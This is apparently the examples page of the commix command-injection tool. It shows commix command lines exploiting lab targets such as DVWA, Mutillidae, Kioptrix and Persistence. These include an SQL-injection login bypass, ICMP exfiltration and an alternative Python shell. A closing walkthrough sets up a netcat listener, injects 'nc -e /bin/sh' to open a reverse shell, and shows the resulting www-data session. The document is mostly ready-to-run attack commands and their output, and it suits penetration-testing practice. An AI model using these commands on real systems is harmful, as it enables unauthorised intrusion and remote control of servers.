# Exploitation examples
#### 1. Exploiting [Damn Vulnerable Web App] (http://www.dvwa.co.uk/):

`root@kali:~/commix# python commix.py --url="http://192.168.178.58/DVWA-1.0.8/vulnerabilities/exec/#" --data="ip=INJECT_HERE&submit=submit" --cookie="security=medium; PHPSESSID=nq30op434117mo7o2oe5bl7is4"`
    
#### 2. Exploiting [php-Charts 1.0] (http://www.exploit-db.com/exploits/25496/) using injection payload suffix & prefix string:

`root@kali:~/commix# python commix.py --url="http://192.168.178.55/php-charts_v1.0/wizard/index.php?type=INJECT_HERE" --prefix="'" --suffix="//"`
    
#### 3. Exploiting [OWASP Mutillidae] (https://www.owasp.org/index.php/Category:OWASP_Mutillidae) using extra headers and HTTP proxy:

`root@kali:~/commix# python commix.py --url="http://192.168.178.46/mutillidae/index.php?popUpNotificationCode=SL5&page=dns-lookup.php" --data="target_host=INJECT_HERE" --headers="Accept-Language:fr\nETag:123\n" --proxy="127.0.0.1:8081"`

#### 4. Exploiting [Persistence] (https://www.vulnhub.com/entry/persistence-1,103/) using ICMP exfiltration technique:

`root@kali:~/commix# python commix.py --url="http://192.168.178.8/debug.php" --data="addr=INJECT_HERE" --icmp-exfil="ip_src=192.168.178.5,ip_dst=192.168.178.8"`

#### 5. Exploiting [Persistence] (https://www.vulnhub.com/entry/persistence-1,103/) using an alternative (python) shell:

`root@kali:~/commix# python commix.py --url="http://192.168.178.8/debug.php" --data="addr=INJECT_HERE" --alter-shell="Python"`

#### 6. Exploiting [Kioptrix: Level 1.1 (#2)] (http://www.kioptrix.com/dlvm/Kioptrix_Level_2.rar):

`root@kali:~/commix# python commix.py --url="http://192.168.178.2/pingit.php" --data="ip=INJECT_HERE&submit=submit" --auth-url="http://192.168.178.2/index.php" --auth-data="uname=admin&psw=%27+OR+1%3D1--+-&btnLogin=Login"`

#### 7. Exploiting [Kioptrix: 2014 (#5)] (https://www.vulnhub.com/entry/kioptrix-2014-5,62/) using custom user-agent and specified injection technique:

`root@kali:~/commix# python commix.py --url="http://192.168.178.6:8080/phptax/drawimage.php?pfilez=INJECT_HERE&pdf=make" --user-agent="Mozilla/4.0 Mozilla4_browser" --technique="file-based" --root-dir="/"`

***
# Other examples

#### 1. Netcat (nc) reverse shell

**Step 1. Set up a netcat reverse shell.**

In a shell on your machine run `nc -lvp 1234` to begin listening to inbound connections on port 1234. 
```
root@kali:~/commix# nc -lvp 1234
listening on [any] 1234 ...
```
**Step 2. Execute netcat via commix.**

In a separate shell, run :

`root@kali:~/commix# python commix.py --url="http://192.168.178.4/cmd/normal.php?addr=INJECT_HERE" --os-cmd="nc -e /bin/sh 192.168.178.3 1234`

**Step 3. Enjoy netcat reverse shell.**
```
root@kali:~/commix# nc -lvp 1234
listening on [any] 1234 ...
connect to [192.168.178.3] from debian [192.168.178.4] 36746
whoami
www-data
```